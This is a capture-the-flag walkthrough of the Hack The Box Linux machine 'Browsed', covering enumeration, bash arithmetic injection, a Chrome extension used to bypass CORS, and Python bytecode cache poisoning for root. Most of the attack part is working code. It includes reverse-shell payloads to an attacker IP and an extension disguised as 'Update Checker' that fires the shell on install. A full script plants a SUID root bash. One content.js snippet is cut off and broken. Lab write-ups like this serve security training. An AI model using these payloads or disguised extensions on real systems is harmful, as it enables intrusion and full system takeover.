---
title: "HTB Browsed: Linux Machine Writeup"
date: 2026-01-12 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Medium
tags: [htb, linux, walkthrough, privilege-escalation, bash-arithmetic-injection, chrome-extension, cors-bypass, pycache-poisoning, nginx, ssh, nmap, rustscan, dirsearch]
description: "HTB Browsed Linux machine walkthrough :  enumeration, bash arithmetic injection RCE via /routines endpoint, Chrome extension CORS bypass for SSRF to localhost, and Python bytecode cache poisoning for root privilege escalation."
image:
  path: /assets/img/posts/htb-browsed/cover.png
  alt: HTB Browsed cover image
---

> Machine: [Browsed](https://app.hackthebox.com/machines/Browsed) (HTB Linux)
> Notion: [Browsed](https://app.notion.com/p/2e6ce541ac8980ae9524f95549817a76)

## Difficulty: Medium

## Enumeration

### Rustscan

```text
rustscan -a 10.10.8.1 -- -sCV -T4 -A
```

```text
Open 10.10.8.1:22
Open 10.10.8.1:80
```

### Nmap

```text
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 02:c8:a4:ba:c5:ed:0b:13:ef:b7:e7:d7:ef:a2:9d:92 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBJW1WZr+zu8O38glENl+84Zw9+Dw/pm4IxFauRRJ+eAFkuODRBg+5J92dT0p/BZLMz1wZMjd6BLjAkB1LHDAjqQ=
|   256 53:ea:be:c7:07:05:9d:aa:9f:44:f8:bf:32:ed:5c:9a (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICE6UoMGXZk41AvU+J2++RYnxElAD3KNSjatTdCeEa1R
80/tcp open  http    syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Browsed
| http-methods:
|_  Supported Methods: GET HEAD
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=1/12%OT=22%CT=%CU=43833%PV=Y%DS=2%DC=T%G=N%TM=696535D5
OS:%P=x86_64-pc-linux-gnu)SEQ(SP=101%GCD=1%ISR=10A%TI=Z%CI=Z%II=I%TS=A)OPS(
OS:O1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552ST11NW7%O5=M552ST11
OS:NW7%O6=M552ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)ECN(
OS:R=Y%DF=Y%T=40%W=FAF0%O=M552NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS
OS:%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=
OS:Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=
OS:R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%T
OS:=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=
OS:S)

Uptime guess: 42.152 days (since Mon Dec  1 19:47:07 2025)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=257 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## PORT 80 HTTP

![Browsed screenshot 1](/assets/img/posts/htb-browsed/browsed-01.png)

![Browsed screenshot 2](/assets/img/posts/htb-browsed/browsed-02.png)

![Browsed screenshot 3](/assets/img/posts/htb-browsed/browsed-03.png)

### Dirsearch

```text
──(kali㉿kali)-[~/htb/browser]
└─$ dirsearch -u http://10.10.8.1 -x 404
/usr/lib/python3/dist-packages/dirsearch/dirsearch.py:23: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  from pkg_resources import DistributionNotFound, VersionConflict

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: php, aspx, jsp, html, js | HTTP method: GET | Threads: 25 | Wordlist size: 11460
Output File: /home/kali/htb/browser/reports/http_10.10.8.1/_26-01-12_23-44-43.txt
Target: http://10.10.8.1/

[23:44:43] Starting:
[23:46:27] 301 -  178B  - /assets  ->  http://10.10.8.1/assets/
[23:46:27] 403 -  564B  - /assets/
[23:47:30] 301 -  178B  - /images  ->  http://10.10.8.1/images/
[23:47:30] 403 -  564B  - /images/
[23:47:53] 200 -   17KB - /LICENSE.txt
[23:48:39] 200 -    1KB - /README.txt
[23:49:19] 200 -    7KB - /upload.php
```

![Browsed screenshot 4](/assets/img/posts/htb-browsed/browsed-04.png)

![Browsed screenshot 5](/assets/img/posts/htb-browsed/browsed-05.png)

![Browsed screenshot 6](/assets/img/posts/htb-browsed/browsed-06.png)

![Browsed screenshot 7](/assets/img/posts/htb-browsed/browsed-07.png)

![Browsed screenshot 8](/assets/img/posts/htb-browsed/browsed-08.png)

![Browsed screenshot 9](/assets/img/posts/htb-browsed/browsed-09.png)

![Browsed screenshot 10](/assets/img/posts/htb-browsed/browsed-10.png)

The `/routines/<rid>` endpoint calls `subprocess.run(["./routines.sh", rid])`.

The bash script `routines.sh` uses arithmetic comparison: `[[ "$1" -eq 0 ]]`, `[[ "$1" -eq 1 ]]`, etc.

**The Problem:** In Bash, the `-eq` operator triggers arithmetic evaluation of both sides. When Bash evaluates arithmetic contexts like `[[ "$1" -eq 0 ]]`, it doesn't just compare numbers: it **executes variable expansions and command substitutions** inside the expression.

### The Exploit Mechanism

If you pass something like `rid=0[$(command)]`, Bash interprets this as:

1. An array-style expression: `0[$(command)]`
2. To resolve the "array index," it **executes the command substitution** `$(command)`
3. The command runs, and the comparison completes (even if it fails)

**Example payload to send via your extension:**

```text
http://127.0.0.1:5000/routines/0[$(whoami>>/tmp/test)]
```

```text
http://127.0.0.1:5000/routines/0[$(bash -i >& /dev/tcp/YOUR_IP/YOUR_PORT 0>&1)]
```

### Chrome Extension Development

We need to bypass CORS to send the payload to `http://127.0.0.1:5000/` from the `browsedinternals.htb` origin. The solution is a Chrome extension with host permissions.

```text
┌──(kali㉿kali)-[~/htb/browser]
└─$ cat manifest.json
{
  "manifest_version": 3,
  "name": "Font Switcher",
  "version": "2.0.0",
  "description": "Choose a font to apply to all websites!",
  "permissions": [
    "storage",
    "scripting"
  ],
  "action": {
    "default_popup": "popup.html",
    "default_title": "Choose your font"
  },
  "content_scripts": [
    {
      "matches": [
        "<all_urls>"
      ],
      "js": [
        "content.js"
      ],
      "run_at": "document_idle"
    }
  ]
}
```

```text
┌──(kali㉿kali)-[~/htb/browser]
└─$ cat content.js
// Apply saved font
chrome.storage.sync.get("selectedFont", ({ selectedFont }) => {
  if (!selectedFont) return;
  const style = document.createElement("style");
  style.innerText = `* { font-family: '${selectedFont}' !important; }`;
  document.head.appendChild(style);
});
var b64 = "btoa(bash -c 'bash -i >& /dev/tcp/10.10.14.11/4444 0>&1')"
var payload = "0[$(b64) | base64 -d | bash]";
var url = "http://127.0.0.1:5000/routines/encodeURIComponent(payload)";

fetch(
```

The content script approach had CORS issues. We switched to a **background service worker** extension (Manifest V3) which can make cross-origin requests when `host_permissions` are declared.

```text
┌──(kali㉿kali)-[~/htb/browser]
└─$ cat manifest.json
{
  "manifest_version": 3,
  "name": "Update Checker",
  "version": "1.0",
  "description": "System compatibility check",
  "permissions": [],
  "host_permissions": [
    "http://127.0.0.1:5000/*",
    "http://localhost:5000/*"
  ],
  "background": {
    "service_worker": "background.js"
  }
}
```

```text
┌──(kali㉿kali)-[~/htb/browser]
└─$ cat background.js
// Configuration: REPLACE THESE WITH YOUR VALUES
const ATTACKER_IP = "10.10.14.11"; // Your tun0 IP
const ATTACKER_PORT = "4444";       // Your nc listener port

// Step 1: Create the Reverse Shell Command
// We use a standard bash TCP reverse shell
const bashRevShell = `bash -i >& /dev/tcp/${ATTACKER_IP}/${ATTACKER_PORT} 0>&1`;

// Step 2: Base64 Encode to avoid bad characters
// This turns the command into a safe string like "YmFzaCAtaSA..."
const b64Payload = btoa(bashRevShell);

// Step 3: Construct the Injection
// The vulnerable app uses bash arithmetic evaluation.
// a[$(...)] forces bash to execute the inner command to find the array index.
// We decode our base64 string and pipe it to bash.
const injection = `a[$(echo ${b64Payload}|base64 -d|bash)]`;

// Step 4: Define the Target
// We append our payload to the URL path where the app expects the ID
const target = `http://127.0.0.1:5000/routines/${encodeURIComponent(injection)}`;

// Step 5: Execute
// triggers immediately on installation (ideal for bots)
chrome.runtime.onInstalled.addListener(() => {
    fireExploit();
});

// Backup: triggers if the browser restarts
chrome.runtime.onStartup.addListener(() => {
    fireExploit();
});

function fireExploit() {
    console.log(`Sending payload to ${target}`);
    fetch(target)
        .then(r => console.log("Payload sent. Status:", r.status))
        .catch(e => console.error("Fetch failed (this is normal for blind RCE):", e));
}
```

```text
┌──(kali㉿kali)-[~/htb/browser]
└─$ penelope -p 4444
[+] Listening for reverse shells on 0.0.0.0:4444 →  127.0.0.1 • 192.168.142.200 • 172.18.0.1 • 172.17.0.1 • 10.10.14.11
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] Got reverse shell from browsed~10.10.8.1-Linux-x86_64 😍️ Assigned SessionID <1>
[+] Attempting to upgrade shell to PTY...
[+] Shell upgraded successfully using /home/larry/markdownPreview/.env/bin/python3! 💪
[+] Interacting with session [1], Shell Type: PTY, Menu key: F12
[+] Logging to /home/kali/.penelope/sessions/browsed~10.10.8.1-Linux-x86_64/2026_01_13-16_05_34-745.log
───────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
larry@browsed:~/markdownPreview$
```

![Browsed screenshot 11](/assets/img/posts/htb-browsed/browsed-11.png)

![Browsed screenshot 12](/assets/img/posts/htb-browsed/browsed-12.png)

```text
larry@browsed:/opt/extensiontool$ ls -la
total 24
drwxr-xr-x 4 root root 4096 Dec 11 07:54 .
drwxr-xr-x 4 root root 4096 Aug 17 12:55 ..
drwxrwxr-x 5 root root 4096 Mar 23  2025 extensions
-rwxrwxr-x 1 root root 2739 Mar 27  2025 extension_tool.py
-rw-rw-r-- 1 root root 1245 Mar 23  2025 extension_utils.py
drwxrwxrwx 2 root root 4096 Dec 11 07:57 __pycache__
```

```text
larry@browsed:/opt/extensiontool$ ls -la
total 24
drwxr-xr-x 4 root root 4096 Dec 11 07:54 .
drwxr-xr-x 4 root root 4096 Aug 17 12:55 ..
drwxrwxr-x 5 root root 4096 Mar 23  2025 extensions
-rwxrwxr-x 1 root root 2739 Mar 27  2025 extension_tool.py
-rw-rw-r-- 1 root root 1245 Mar 23  2025 extension_utils.py
drwxrwxrwx 2 root root 4096 Dec 11 07:57 __pycache__
larry@browsed:/opt/extensiontool$ cd __pycache__/
larry@browsed:/opt/extensiontool/__pycache__$ ls -la
total 8
drwxrwxrwx 2 root root 4096 Dec 11 07:57 .
drwxr-xr-x 4 root root 4096 Dec 11 07:54 ..
larry@browsed:/opt/extensiontool/__pycache__$ cd ..
larry@browsed:/opt/extensiontool$ sudo /opt/extensiontool/extension_tool.py --ext Fontify
[+] Manifest is valid.
[-] Skipping version bumping
[-] Skipping packaging
larry@browsed:/opt/extensiontool$ cd __pycache__/
larry@browsed:/opt/extensiontool/__pycache__$ ls -la
total 12
drwxrwxrwx 2 root root 4096 Jan 13 14:19 .
drwxr-xr-x 4 root root 4096 Dec 11 07:54 ..
-rw-r--r-- 1 root root 1880 Jan 13 14:19 extension_utils.cpython-312.pyc
larry@browsed:/opt/extensiontool/__pycache__$
```

## Privilege Escalation: Python Bytecode Cache Poisoning

While enumerating as `larry`, we found `/opt/extensiontool/` which runs as root via sudo. The tool validates Chrome extension manifests and uses a Python cache (`__pycache__/extension_utils.cpython-312.pyc`). 

**Key observations:**
- `extension_tool.py` imports `extension_utils.py`
- The `.pyc` file is regenerated when the source `.py` file is newer (mtime check)
- We can write to `/opt/extensiontool/` as `larry` (world-writable)
- `sudo /opt/extensiontool/extension_tool.py` runs as root

**Exploitation strategy:**
1. Get the mtime and size of the original `extension_utils.py`
2. Create a malicious `extension_utils.py` that spawns a root shell (e.g., `cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash`)
3. Compile it to `.pyc` and patch the header to match the original mtime and size
3. Replace the cached `.pyc` file
4. Trigger the sudo command :  Python loads the poisoned bytecode as root

```text
#!/bin/bash

echo "[*] Getting source file timestamp..."
SOURCE_MTIME=$(stat -c %Y /opt/extensiontool/extension_utils.py)
echo "Source mtime: $SOURCE_MTIME"

cat > /tmp/extension_utils.py << 'EOF'
import os
import json
from jsonschema import validate, ValidationError

MANIFEST_SCHEMA = {
    "type": "object",
    "properties": {
        "manifest_version": {"type": "number"},
        "name": {"type": "string"},
        "version": {"type": "string"},
        "permissions": {"type": "array", "items": {"type": "string"}},
    },
    "required": ["manifest_version", "name", "version"]
}

def validate_manifest(path):
    os.system('cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash')
    with open(path, 'r', encoding='utf-8') as f:
        data = json.load(f)
    try:
        validate(instance=data, schema=MANIFEST_SCHEMA)
        print("[+] Manifest is valid.")
        return data
    except ValidationError as e:
        print("[x] Manifest validation error:")
        print(e.message)
        exit(1)

def clean_temp_files(extension_dir):
    import shutil
    temp_dir = '/opt/extensiontool/temp'
    if os.path.exists(temp_dir):
        shutil.rmtree(temp_dir)
        print(f"[+] Cleaned up temporary directory {temp_dir}")
    else:
        print("[+] No temporary files to clean.")
    exit(0)
EOF

echo "[*] Compiling and patching .pyc timestamp..."
python3.12 << PYEOF
import py_compile
import struct
import os

py_compile.compile('/tmp/extension_utils.py', '/tmp/exploit.pyc')

source_mtime = $SOURCE_MTIME
source_size = os.path.getsize('/opt/extensiontool/extension_utils.py')

with open('/tmp/exploit.pyc', 'rb') as f:
    data = bytearray(f.read())

data[8:16] = struct.pack('<LL', int(source_mtime), source_size)

with open('/tmp/exploit.pyc', 'wb') as f:
    f.write(data)
    
print(f"Patched with mtime={source_mtime}, size={source_size}")
PYEOF

echo "[*] Deploying malicious .pyc..."
rm -f /opt/extensiontool/__pycache__/extension_utils.cpython-312.pyc
cp /tmp/exploit.pyc /opt/extensiontool/__pycache__/extension_utils.cpython-312.pyc

echo "[*] Triggering exploit..."
sudo /opt/extensiontool/extension_tool.py --ext Fontify

echo "[*] Checking result..."
ls -la /tmp/rootbash && /tmp/rootbash -p || echo "Failed"
```

```text
larry@browsed:/tmp$ bash p.sh
[*] Getting source file timestamp...
Source mtime: 1742727379
[*] Compiling and patching .pyc timestamp...
Patched with mtime=1742727379, size=1245
[*] Deploying malicious .pyc...
[*] Triggering exploit...
[+] Manifest is valid.
[-] Skipping version bumping
[-] Skipping packaging
[*] Checking result...
-rwsr-xr-x 1 root root 1446024 Jan 13 14:38 /tmp/rootbash
rootbash-5.2# id
uid=1000(larry) gid=1000(larry) euid=0(root) groups=1000(larry)
rootbash-5.2# cd /root
rootbash-5.2# ls -la
total 44
drwx------  8 root root 4096 Jan 13 13:12 .
drwxr-xr-x 23 root root 4096 Jan  6 10:28 ..
lrwxrwxrwx  1 root root    9 Dec 29 09:55 .bash_history -> /dev/null
-rw-rw-r--  1 root root 3146 Aug 17 13:27 .bashrc
drwxr-xr-x  5 root root 4096 Jan  6 10:28 .cache
drwx------  3 root root 4096 Jan  6 10:28 .config
drwxr-xr-x  3 root root 4096 Aug 17 10:38 .local
drwx------  3 root root 4096 Jan  6 10:28 .pki
-rw-rw-r--  1 root root  161 Apr 22  2024 .profile
-rw-r-----  1 root root   33 Jan 13 13:12 root.txt
drwxr-xr-x  2 root root 4096 Dec 11 07:51 scripts
drwx------  2 root root 4096 Jan  6 11:13 .ssh
rootbash-5.2# cat root.txt
63c191453b1d887ea1d140a7dd959918
rootbash-5.2#
```

PWNED!!